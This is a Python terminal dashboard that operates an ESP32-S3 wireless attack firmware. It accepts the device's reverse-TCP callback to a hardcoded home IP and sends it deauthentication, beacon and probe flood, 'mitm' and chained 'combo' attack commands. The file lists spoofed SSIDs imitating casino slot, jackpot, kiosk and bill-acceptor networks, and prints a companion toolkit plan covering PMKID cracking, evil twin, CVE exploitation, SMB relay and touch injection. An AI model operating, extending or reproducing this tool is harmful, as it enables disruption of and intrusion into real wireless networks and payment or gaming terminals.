#!/usr/bin/env python3
"""
ESP32 Wireless Attack Tool - Control Dashboard
==============================================
Terminal dashboard for the ESP32-S3 wireless attack firmware. The firmware
speaks one command per line over both TCP and USB serial; this dashboard
drives it and renders the telemetry.

Connection modes:

  Listen (default)  The ESP32 dials out to this machine (firmware HOME_IP,
                    port 8080). Start the dashboard first, then power-cycle
                    or reset the ESP32 so it retries.
      python3 dashboard.py [--bind 0.0.0.0] [--port 8080]

  Connect           The dashboard dials a device or a TCP-UART relay.
      python3 dashboard.py --connect 192.168.1.50
      python3 dashboard.py --connect 127.0.0.1   # tcpuart relay

  Serial            Direct USB serial; the port is auto-detected when omitted.
      python3 dashboard.py --serial
      python3 dashboard.py --serial /dev/ttyACM0

In listen mode the dashboard advertises _esp32dash._tcp over mDNS, so the
firmware can find this machine even when its DHCP address changes. Use
home <ip> on the device (USB serial or TCP) to pin an address explicitly.

help, status, mac, ssid_pool and toolkit are answered locally by the dashboard.
home <ip> and all attack commands are forwarded to the firmware.
"""

import argparse
import os
import re
import select
import socket
import struct
import sys
import threading
import time

DEVICE_MAC = "cc:ba:97:12:59:18"
DEFAULT_PORT = 8080
DEFAULT_BAUD = 115200
TITLE = "ESP32 Wireless Attack Tool - Control Dashboard"

# SSID pool mirrored from wireless_attack.ino (51 entries after filtering).
SSID_POOL = (
    "FateSystem-Jackpot", "Grover-Terminal-01", "TITA-Kiosk-Cash",
    "DSFL2-GameNet", "LinkedJackpot-LAN", "MPOST-Validator",
    "HASP-Sentinel-NET", "LiteNetSync-UDP", "Kiosk-Monitor-01",
    "Kiosk-Monitor-02", "Kiosk-Monitor-03", "TerminalSync-Bank",
    "SlotBank-A3", "SlotBank-B7", "Redemption-Cash",
    "Ticket-Disp-01", "BillAcceptor-NET", "Upd-Printer-01",
    "NVIDIA-GameNET", "Chrome-Kiosk-01", "Windows-IoT",
    "LTSC-2019-Term", "Venue-WiFi", "Venue-Guest",
    "Venue-Staff", "Venue-IoT", "KioskCloud-Mgmt",
    "Fuzhou-TITA-01", "Fuzhou-TITA-02", "Fuzhou-TITA-03",
    "FateSystem-Audio", "LED-Bezel-Ctrl", "Tamper-Switch-NET",
    "Printer-Receipt-01", "CardReader-Mag", "NFC-Reader-01",
    "QR-Scanner-NET", "SMB-Games-Share", "SQL-DB-Gaming",
    "DAC-PAC-Backup", "PXL-Linked-Jack", "BGJPU-Config-NET",
    "NRPROJ-Dev-NET", "LiteNetLib-01", "LiteNetLib-02",
    "MPOST-Serial-01", "COM3-Validator", "COM4-Fallback",
    "COM5-Dispenser", "COM6-Printer", "UPDD-Touch-NET",
)

RE_SCAN = re.compile(r"^scan(?:\s+([1-9]|1[0-3]))?$", re.IGNORECASE)
RE_DEAUTH = re.compile(
    r"^deauth(?:\s+((?:[0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}))?$", re.IGNORECASE
)
RE_COUNT = re.compile(r"^(beacon|probe)(?:\s+(\d{1,4}))?$", re.IGNORECASE)
RE_HOME = re.compile(r"^home(?:\s+(\S{1,63}))?$", re.IGNORECASE)
RE_HOSTNAME = re.compile(r"^[a-z0-9]([a-z0-9-]*[a-z0-9])?(\.[a-z0-9]([a-z0-9-]*[a-z0-9])?)*$")


class Colors:
    RESET = "\033[0m"
    DIM = "\033[2m"
    BOLD = "\033[1m"
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    BLUE = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN = "\033[96m"
    WHITE = "\033[97m"


def paint(text, color, enabled):
    """Wrap text in an ANSI color when enabled."""
    if not enabled or not color:
        return text
    return "%s%s%s" % (color, text, Colors.RESET)


def valid_ipv4(value):
    parts = value.split(".")
    if len(parts) != 4:
        return False
    return all(part.isdigit() and 0 <= int(part) <= 255 for part in parts)


def local_addresses():
    """Best-effort list of this machine's non-loopback IPv4 addresses."""
    addrs = set()
    try:
        addrs.update(socket.gethostbyname_ex(socket.gethostname())[2])
    except OSError:
        pass
    probe = None
    try:
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        probe.connect(("10.255.255.255", 1))
        addrs.add(probe.getsockname()[0])
    except OSError:
        pass
    finally:
        if probe:
            probe.close()
    return sorted(a for a in addrs if not a.startswith("127."))


class Transport:
    """Common transport interface. poll() returns (kind, value) events."""

    mode = "none"

    def start(self):
        pass

    def poll(self, timeout):
        return []

    def connected(self):
        return False

    def peer(self):
        return "-"

    def send_raw(self, data):
        return False

    def close(self):
        pass


class TCPListenTransport(Transport):
    """Server transport for the firmware's reverse-TCP dial-out."""

    mode = "listen"

    def __init__(self, bind_addr, port):
        self.bind_addr = bind_addr
        self.port = port
        self.server = None
        self.conn = None
        self._peer = ""

    def start(self):
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((self.bind_addr, self.port))
        server.listen(2)
        server.setblocking(False)
        self.server = server

    def connected(self):
        return self.conn is not None

    def peer(self):
        return self._peer or "-"

    def _drop(self):
        if self.conn is not None:
            try:
                self.conn.close()
            except OSError:
                pass
        self.conn = None
        self._peer = ""

    def poll(self, timeout):
        events = []
        if self.server is None:
            return events
        socks = [self.server]
        if self.conn is not None:
            socks.append(self.conn)
        try:
            readable, _, _ = select.select(socks, [], [], timeout)
        except (OSError, ValueError):
            return events
        for sock in readable:
            if sock is self.server:
                try:
                    conn, addr = self.server.accept()
                except OSError:
                    continue
                conn.setblocking(False)
                if self.conn is not None:
                    self._drop()
                    events.append(("log", "previous connection replaced"))
                self.conn = conn
                self._peer = "%s:%s" % (addr[0], addr[1])
                events.append(("connected", self._peer))
                continue
            try:
                data = sock.recv(4096)
            except BlockingIOError:
                continue
            except OSError:
                data = b""
            if data:
                events.append(("data", data.decode("utf-8", "replace")))
            else:
                self._drop()
                events.append(("disconnected", "device closed the connection"))
        return events

    def send_raw(self, data):
        if self.conn is None:
            return False
        try:
            self.conn.sendall(data)
        except OSError:
            self._drop()
            return False
        return True

    def close(self):
        self._drop()
        if self.server is not None:
            try:
                self.server.close()
            except OSError:
                pass
            self.server = None


class TCPConnectTransport(Transport):
    """Client transport with automatic retry (direct device or tcpuart)."""

    mode = "connect"
    RETRY_DELAY = 5.0

    def __init__(self, host, port):
        self.host = host
        self.port = port
        self.sock = None
        self._last_attempt = 0.0

    def connected(self):
        return self.sock is not None

    def peer(self):
        return "%s:%s" % (self.host, self.port)

    def _drop(self):
        if self.sock is not None:
            try:
                self.sock.close()
            except OSError:
                pass
        self.sock = None

    def poll(self, timeout):
        events = []
        if self.sock is None:
            now = time.monotonic()
            if now - self._last_attempt >= self.RETRY_DELAY:
                self._last_attempt = now
                events.append(("log", "connecting to %s:%s ..." % (self.host, self.port)))
                try:
                    sock = socket.create_connection((self.host, self.port), timeout=3)
                    sock.setblocking(False)
                    self.sock = sock
                    events.append(("connected", self.peer()))
                except OSError as exc:
                    events.append(("error", "connect failed: %s (retrying)" % exc))
            if self.sock is None:
                return events
        try:
            readable, _, _ = select.select([self.sock], [], [], timeout)
        except (OSError, ValueError):
            readable = []
        for sock in readable:
            try:
                data = sock.recv(4096)
            except BlockingIOError:
                continue
            except OSError:
                data = b""
            if data:
                events.append(("data", data.decode("utf-8", "replace")))
            else:
                self._drop()
                self._last_attempt = time.monotonic()
                events.append(("disconnected", "device closed the connection"))
        return events

    def send_raw(self, data):
        if self.sock is None:
            return False
        try:
            self.sock.sendall(data)
        except OSError:
            self._drop()
            self._last_attempt = time.monotonic()
            return False
        return True

    def close(self):
        self._drop()


class SerialTransport(Transport):
    """Direct USB serial transport with auto-detection and retry."""

    mode = "serial"
    RETRY_DELAY = 3.0

    def __init__(self, port, baud):
        self.port = port
        self.baud = baud
        self.ser = None
        self._last_attempt = 0.0

    @staticmethod
    def autodetect():
        try:
            from serial.tools import list_ports
        except ImportError:
            return None
        fallback = None
        for info in list_ports.comports():
            haystack = " ".join(
                part for part in (info.description, info.manufacturer, info.product) if part
            ).lower()
            if info.vid == 0x303A or "esp32" in haystack or "espressif" in haystack:
                return info.device
            if fallback is None and ("ttyacm" in info.device or "ttyusb" in info.device):
                fallback = info.device
        return fallback

    def connected(self):
        return self.ser is not None

    def peer(self):
        return self.port or "auto-detect"

    def _open_once(self):
        try:
            import serial
        except ImportError:
            return ("error", "pyserial is not installed (pip install pyserial)")
        try:
            self.ser = serial.Serial(self.port, self.baud, timeout=0, write_timeout=2)
        except Exception as exc:  # pyserial raises SerialException and friends
            self.ser = None
            return ("error", "serial open failed on %s: %s (retrying)" % (self.port, exc))
        time.sleep(1.2)  # let the board settle after opening the port
        return ("connected", self.port)

    def poll(self, timeout):
        events = []
        now = time.monotonic()
        if self.ser is None:
            if self.port is None:
                self.port = self.autodetect()
                if self.port is None:
                    if now - self._last_attempt >= self.RETRY_DELAY:
                        self._last_attempt = now
                        events.append(("error", "waiting for an ESP32 USB serial port ..."))
                    return events
            if now - self._last_attempt >= self.RETRY_DELAY:
                self._last_attempt = now
                events.append(self._open_once())
                if self.ser is None:
                    return events
        try:
            waiting = self.ser.in_waiting
            data = self.ser.read(waiting) if waiting else b""
        except Exception as exc:
            try:
                self.ser.close()
            except Exception:
                pass
            self.ser = None
            self._last_attempt = time.monotonic()
            events.append(("disconnected", "serial error: %s" % exc))
            return events
        if data:
            events.append(("data", data.decode("utf-8", "replace")))
        return events

    def send_raw(self, data):
        if self.ser is None:
            return False
        try:
            self.ser.write(data)
        except Exception:
            try:
                self.ser.close()
            except Exception:
                pass
            self.ser = None
            self._last_attempt = time.monotonic()
            return False
        return True

    def close(self):
        if self.ser is not None:
            try:
                self.ser.close()
            except Exception:
                pass
        self.ser = None


class Dashboard:
    """Interactive console around a transport."""

    def __init__(self, transport, color):
        self.transport = transport
        self.color = color
        self.running = True
        self.started = time.monotonic()
        self.commands_sent = 0
        self.telemetry_lines = 0
        self.last_command = "-"
        self.last_event = "-"
        self.attack_mode = "idle"
        self._partial = ""

    # -- output ---------------------------------------------------------
    def paint(self, text, color=None):
        return paint(text, color, self.color)

    def emit(self, text="", color=None, timestamp=True):
        if timestamp:
            clock = self.paint("[%s]" % time.strftime("%H:%M:%S"), Colors.DIM)
            line = "%s %s" % (clock, self.paint(text, color))
        else:
            line = self.paint(text, color)
        print(line, flush=True)

    def banner(self):
        self.emit("=" * 62, Colors.BOLD, timestamp=False)
        self.emit("  %s" % TITLE, Colors.BOLD, timestamp=False)
        self.emit("  ESP32-S3 v3.1 | MAC %s" % DEVICE_MAC, Colors.CYAN, timestamp=False)
        self.emit("=" * 62, Colors.BOLD, timestamp=False)
        if isinstance(self.transport, TCPListenTransport):
            self.emit("Mode: LISTEN - waiting for the ESP32 to dial in", Colors.GREEN,
                      timestamp=False)
            shown = local_addresses()
            bind = self.transport.bind_addr
            if bind in ("0.0.0.0", "::"):
                targets = shown or ["<this machine's LAN IP>"]
            else:
                targets = [bind]
            for address in targets:
                self.emit("  listening on %s:%s" % (address, self.transport.port),
                          Colors.CYAN, timestamp=False)
            self.emit("  mDNS: advertising _esp32dash._tcp for auto-discovery",
                      Colors.DIM, timestamp=False)
            self.emit("  firmware HOME_HOST is 104.15.37.10; use home <ip|host> "
                      "to change it", Colors.DIM, timestamp=False)
        elif isinstance(self.transport, TCPConnectTransport):
            self.emit("Mode: CONNECT to %s" % self.transport.peer(), Colors.GREEN,
                      timestamp=False)
        else:
            self.emit("Mode: SERIAL on %s @ %s baud" % (self.transport.peer(),
                                                       self.transport.baud),
                      Colors.GREEN, timestamp=False)
        self.emit("")

    def menu(self):
        rows = (
            ("1", "help", "this menu"),
            ("2", "scan", "scan all channels"),
            ("3", "scan <ch>", "scan one channel (1-13)"),
            ("4", "deauth [mac]", "deauth all APs or one BSSID"),
            ("5", "beacon [n]", "beacon flood (default 50)"),
            ("6", "probe [n]", "probe flood (default 100)"),
            ("7", "mitm", "passive scan, 15 s"),
            ("8", "combo", "full 4-phase chain"),
            ("9", "stop", "stop the attack"),
            ("10", "status", "local link/telemetry state"),
            ("11", "ssid_pool", "local spoofed SSID list"),
            ("12", "mac", "device MAC"),
            ("13", "home <ip|host>", "set dashboard address on device"),
            ("14", "toolkit", "Kali companion toolkit map"),
            ("0", "quit", "stop and exit"),
        )
        self.emit("Commands (number or name):", Colors.BOLD)
        for number, name, description in rows:
            self.emit("  %-3s %-14s %s" % (number, name, description), Colors.WHITE)
        self.emit("")

    def colorize(self, line):
        lowered = line.lower()
        if line.startswith("STATUS:"):
            return Colors.GREEN
        if line.startswith("PHASE:"):
            return Colors.MAGENTA
        if line.startswith(("SCAN:", "BEACON:", "PROBE:", "DEAUTH:", "MITM:",
                            "ATTACK_POOL:")):
            return Colors.CYAN
        if line.startswith(("UNKNOWN_COMMAND:", "HELP")):
            return Colors.YELLOW
        if "fail" in lowered or "error" in lowered or "invalid" in lowered:
            return Colors.RED
        return None


    # -- events ---------------------------------------------------------
    def handle_events(self, events):
        for kind, value in events:
            if kind == "connected":
                self.last_event = "connected to %s" % value
                self.emit("CONNECTED via %s - %s" % (self.transport.mode, value),
                          Colors.GREEN, timestamp=False)
                self.emit("Waiting for device banner. Type 1 for the menu.", Colors.DIM,
                          timestamp=False)
            elif kind == "disconnected":
                self.last_event = value
                self.emit("DISCONNECTED: %s" % value, Colors.YELLOW, timestamp=False)
                if self.transport.mode == "listen":
                    self.emit("Waiting for the ESP32 to reconnect...", Colors.DIM,
                              timestamp=False)
                else:
                    self.emit("Reconnecting automatically...", Colors.DIM, timestamp=False)
            elif kind == "data":
                self.rx_text(value)
            elif kind == "log":
                self.emit(value, Colors.YELLOW)
            elif kind == "error":
                self.emit(value, Colors.RED)

    def rx_text(self, chunk):
        self._partial += chunk
        while "\n" in self._partial:
            raw, self._partial = self._partial.split("\n", 1)
            line = raw.rstrip("\r")
            if not line:
                continue
            self.telemetry_lines += 1
            self.last_event = line
            self.emit(line, self.colorize(line))

    def status(self):
        state = ("connected to %s" % self.transport.peer()
                 if self.transport.connected() else "not connected")
        uptime = int(time.monotonic() - self.started)
        self.emit("Transport : %s (%s)" % (self.transport.mode, state), Colors.CYAN)
        self.emit("Attack    : %s" % self.attack_mode, Colors.CYAN)
        self.emit("Uptime    : %d:%02d:%02d" % (uptime // 3600, (uptime // 60) % 60,
                                                uptime % 60), Colors.CYAN)
        self.emit("Commands  : %d sent, last %s" % (self.commands_sent,
                                                    self.last_command), Colors.CYAN)
        self.emit("Telemetry : %d lines, last %s" % (self.telemetry_lines,
                                                     self.last_event), Colors.CYAN)

    def show_ssid_pool(self):
        self.emit("%d spoofed SSIDs:" % len(SSID_POOL), Colors.CYAN)
        for index, ssid in enumerate(SSID_POOL, 1):
            self.emit("  %2d. %s" % (index, ssid), Colors.WHITE)

    def show_toolkit(self):
        """Print the Kali-side companion toolkit map; the scripts run off-device."""
        self.emit("Companion toolkit: wireless_toolkit/ (Kali host, root, not the ESP32)", Colors.CYAN)
        rows = (
            ("01_recon_wifi.sh", "phase 1", "monitor iface + survey pcapng"),
            ("02_pmkid_capture.sh", "phase 2A", "hcxdumptool capture + convert"),
            ("02b_crack_22000.sh", "phase 2A", "hashcat 22000 ladder"),
            ("03_evil_twin/start.sh", "phase 2C", "twin + portal + PSK check"),
            ("04_er605_probe.py", "phase 3/4", "read-only Omada fingerprint"),
            ("05_cve_2025_7850.py", "phase 4A", "WireGuard-key injection + listener"),
            ("05b_pptp_cve_2024_5227.sh", "phase 4A/B", "PPTP username injection"),
            ("06_lnl.py", "phase 6", "LiteNetLib forge/listen/replay"),
            ("07_smb_relay.sh", "phase 5", "signing audit + relay"),
            ("08_touch_inject.ps1", "phase 8.8", "UPDD tap template"),
        )
        for script, phase, description in rows:
            self.emit("  %-26s %-10s %s" % (script, phase, description), Colors.WHITE)
        self.emit("Run order: 01 -> 02 -> 02b -> 03 -> 04 -> 05/05b -> 06 -> 07 -> 08",
                  Colors.DIM)
        self.emit("Docs: wireless_toolkit/docs/ (design doc Appendix C) | "
                  "evidence: wireless_toolkit/evidence/", Colors.DIM)

    def send(self, command):
        if not self.transport.connected():
            if isinstance(self.transport, TCPListenTransport):
                self.emit("Not connected - waiting for the ESP32 to dial in.", Colors.RED)
            else:
                self.emit("Not connected - reconnecting.", Colors.RED)
            return
        if not self.transport.send_raw((command + "\n").encode()):
            self.emit("Send failed - connection dropped.", Colors.RED)
            return
        self.commands_sent += 1
        self.last_command = command
        name = command.split()[0].lower()
        if name in ("beacon", "probe", "deauth", "mitm", "combo"):
            self.attack_mode = name
        elif name == "stop":
            self.attack_mode = "idle"
        self.emit(">>> %s" % command, Colors.BOLD)

    def ask(self, prompt, default=""):
        if not sys.stdin.isatty():
            return default
        try:
            value = input(self.paint(prompt, Colors.CYAN))
        except EOFError:
            return default
        return value.strip() or default

    def handle(self, text):
        """Handle one input line. Returns False when quitting."""
        command = text.strip()
        if not command:
            return True
        lowered = command.lower()

        numbers = {
            "1": "help", "2": "scan", "7": "mitm", "8": "combo", "9": "stop",
            "10": "status", "11": "ssid_pool", "12": "mac", "14": "toolkit",
            "0": "quit",
        }
        if lowered in numbers:
            lowered = numbers[lowered]
        elif lowered == "3":
            channel = self.ask("Channel 1-13 [all]: ")
            if channel:
                if not channel.isdigit() or not 1 <= int(channel) <= 13:
                    self.emit("Channel must be 1-13.", Colors.RED)
                    return True
                lowered = "scan %s" % channel
            else:
                lowered = "scan"
        elif lowered == "4":
            mac = self.ask("BSSID aa:bb:cc:dd:ee:ff [all]: ")
            lowered = ("deauth %s" % mac) if mac else "deauth"
        elif lowered in ("5", "6"):
            default = "50" if lowered == "5" else "100"
            count = self.ask("Count [%s]: " % default, default)
            kind = "beacon" if default == "50" else "probe"
            lowered = "%s %s" % (kind, count)
        elif lowered == "13":
            host = self.ask("Dashboard IP or hostname on device: ")
            lowered = ("home %s" % host) if host else "home"

        if lowered in ("quit", "exit", "q"):
            return False
        if lowered == "help":
            self.menu()
            return True
        if lowered == "status":
            self.status()
            return True
        if lowered == "ssid_pool":
            self.show_ssid_pool()
            return True
        if lowered == "toolkit":
            self.show_toolkit()
            return True
        if lowered == "mac":
            self.emit("Device MAC: %s" % DEVICE_MAC, Colors.CYAN)
            return True

        normalized = self.normalize(lowered)
        if normalized is None:
            self.emit("Unknown command '%s'. Type 1 for the menu." % command, Colors.YELLOW)
            return True
        self.send(normalized)
        return True

    @staticmethod
    def normalize(command):
        """Validate a typed command and return the canonical wire form."""
        match = RE_SCAN.fullmatch(command)
        if match:
            return "scan" + ((" " + match.group(1)) if match.group(1) else "")
        match = RE_DEAUTH.fullmatch(command)
        if match:
            mac = match.group(1)
            return "deauth" + ((" " + mac.lower()) if mac else "")
        match = RE_COUNT.fullmatch(command)
        if match:
            kind = match.group(1).lower()
            if match.group(2) is None:
                return kind
            count = int(match.group(2))
            if count <= 0:
                count = 50 if kind == "beacon" else 100
            return "%s %d" % (kind, count)
        match = RE_HOME.fullmatch(command)
        if match:
            if match.group(1) is None:
                return "home"
            host = match.group(1).lower()
            if host.replace(".", "").isdigit():
                allowed = valid_ipv4(host)
            else:
                allowed = bool(RE_HOSTNAME.fullmatch(host))
            if allowed:
                return "home %s" % host
        if command in ("mitm", "combo", "stop"):
            return command
        return None


class MDNSAdvertiser:
    """Minimal mDNS responder advertising _esp32dash._tcp on the LAN.

    Keeps the firmware able to find this machine when the DHCP address
    changes; the firmware falls back to it when its configured home host
    does not answer.
    """

    SERVICE = "_esp32dash._tcp.local"
    TTL = 120

    def __init__(self, port):
        self.port = port
        self.sock = None
        self.thread = None
        self._stop = threading.Event()

    def start(self):
        sock = None
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            if hasattr(socket, "SO_REUSEPORT"):
                try:
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
                except OSError:
                    pass
            sock.bind(("", 5353))
            membership = socket.inet_aton("224.0.0.251") + socket.inet_aton("0.0.0.0")
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, membership)
            sock.settimeout(0.4)
        except OSError:
            if sock is not None:
                sock.close()
            return False
        self.sock = sock
        self.thread = threading.Thread(target=self._run, name="mdns", daemon=True)
        self.thread.start()
        return True

    @staticmethod
    def _name(text):
        out = b""
        for label in text.rstrip(".").split("."):
            out += bytes((len(label),)) + label.encode()
        return out + b"\x00"

    def _record(self, name, rtype, rdata, flush=False):
        cls = 0x8001 if flush else 0x0001
        head = self._name(name) + struct.pack("!HHIH", rtype, cls, self.TTL, len(rdata))
        return head + rdata

    def _build_response(self):
        instance = "esp32dash-%s" % DEVICE_MAC.replace(":", "")[-6:]
        qualified = "%s.%s" % (instance, self.SERVICE)
        target = "%s.local" % instance
        srv = struct.pack("!HHH", 0, 0, self.port) + self._name(target)
        answers = [self._record(self.SERVICE, 12, self._name(qualified))]
        extra = [
            self._record(qualified, 33, srv, True),
            self._record(qualified, 16, b"\x07path=/", True),
        ]
        for address in local_addresses():
            try:
                extra.append(self._record(target, 1, socket.inet_aton(address), True))
            except OSError:
                continue
        flags = 0x8400
        header = struct.pack("!HHHHHH", 0, flags, len(answers), 0, 0, len(extra))
        return header + b"".join(answers + extra)

    def _run(self):
        while not self._stop.is_set():
            try:
                payload, addr = self.sock.recvfrom(9000)
            except socket.timeout:
                continue
            except OSError:
                break
            low = payload.lower()
            if (b"_esp32dash" not in low and b"esp32dash-" not in low
                    and b"_services._dns-sd" not in low):
                continue
            try:
                packet = self._build_response()
                self.sock.sendto(packet, ("224.0.0.251", 5353))
                # Legacy one-shot queries come from an ephemeral port; answer the
                # source address/port so those clients see the reply (RFC 6762 6.7).
                self.sock.sendto(packet, addr)
            except OSError:
                continue

    def stop(self):
        self._stop.set()
        if self.sock is not None:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None
        if self.thread is not None:
            self.thread.join(timeout=1.5)
            self.thread = None


def read_stdin(timeout):
    try:
        readable, _, _ = select.select([sys.stdin], [], [], timeout)
    except (OSError, ValueError):
        return ""
    if not readable:
        return ""
    line = sys.stdin.readline()
    if line == "":
        return None
    return line.rstrip("\r\n")


def build_parser():
    parser = argparse.ArgumentParser(
        description="Terminal dashboard for the ESP32-S3 wireless attack firmware.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    group = parser.add_mutually_exclusive_group()
    group.add_argument("--listen", action="store_true",
                       help="wait for the ESP32's reverse TCP connection (default)")
    group.add_argument("--connect", metavar="HOST",
                       help="dial a device or tcpuart relay instead of listening")
    group.add_argument("--serial", nargs="?", const="auto", metavar="PORT",
                       help="use USB serial (auto-detect when PORT is omitted)")
    parser.add_argument("--bind", default="0.0.0.0",
                        help="listen address (default 0.0.0.0)")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT,
                        help="TCP port (default %d)" % DEFAULT_PORT)
    parser.add_argument("--baud", type=int, default=DEFAULT_BAUD,
                        help="serial baud rate (default %d)" % DEFAULT_BAUD)
    parser.add_argument("--no-color", action="store_true", help="disable ANSI colors")
    parser.add_argument("--no-advertise", action="store_true",
                        help="do not advertise _esp32dash._tcp over mDNS")
    return parser


def main(argv=None):
    args = build_parser().parse_args(argv)
    use_color = (not args.no_color) and "NO_COLOR" not in os.environ and sys.stdout.isatty()

    if args.serial is not None:
        port = None if args.serial == "auto" else args.serial
        transport = SerialTransport(port, args.baud)
    elif args.connect:
        transport = TCPConnectTransport(args.connect, args.port)
    else:
        transport = TCPListenTransport(args.bind, args.port)

    dashboard = Dashboard(transport, use_color)
    dashboard.banner()

    try:
        transport.start()
    except OSError as exc:
        dashboard.emit("Cannot start %s transport: %s" % (transport.mode, exc),
                       Colors.RED)
        if isinstance(transport, TCPListenTransport):
            dashboard.emit("Is another dashboard/tcpuart already using port %d? "
                           "Try --port %d." % (transport.port, transport.port + 1),
                           Colors.DIM)
        return 1

    advertiser = None
    if isinstance(transport, TCPListenTransport) and not args.no_advertise:
        advertiser = MDNSAdvertiser(transport.port)
        if not advertiser.start():
            advertiser = None
            dashboard.emit("mDNS advertising unavailable (port 5353 busy?) - "
                           "the firmware can still use home <ip|host>.",
                           Colors.DIM, timestamp=False)

    dashboard.menu()
    dashboard.emit("Ready. Ctrl-C quits.", Colors.DIM)

    try:
        while True:
            dashboard.handle_events(transport.poll(0.15))
            line = read_stdin(0)
            if line is None:
                break
            if line and not dashboard.handle(line):
                break
    except KeyboardInterrupt:
        print()
    finally:
        if advertiser is not None:
            advertiser.stop()
        if transport.connected():
            transport.send_raw(b"stop\n")
            time.sleep(0.2)
        transport.close()
        dashboard.emit("Dashboard closed.", Colors.GREEN)
    return 0


if __name__ == "__main__":
    sys.exit(main())







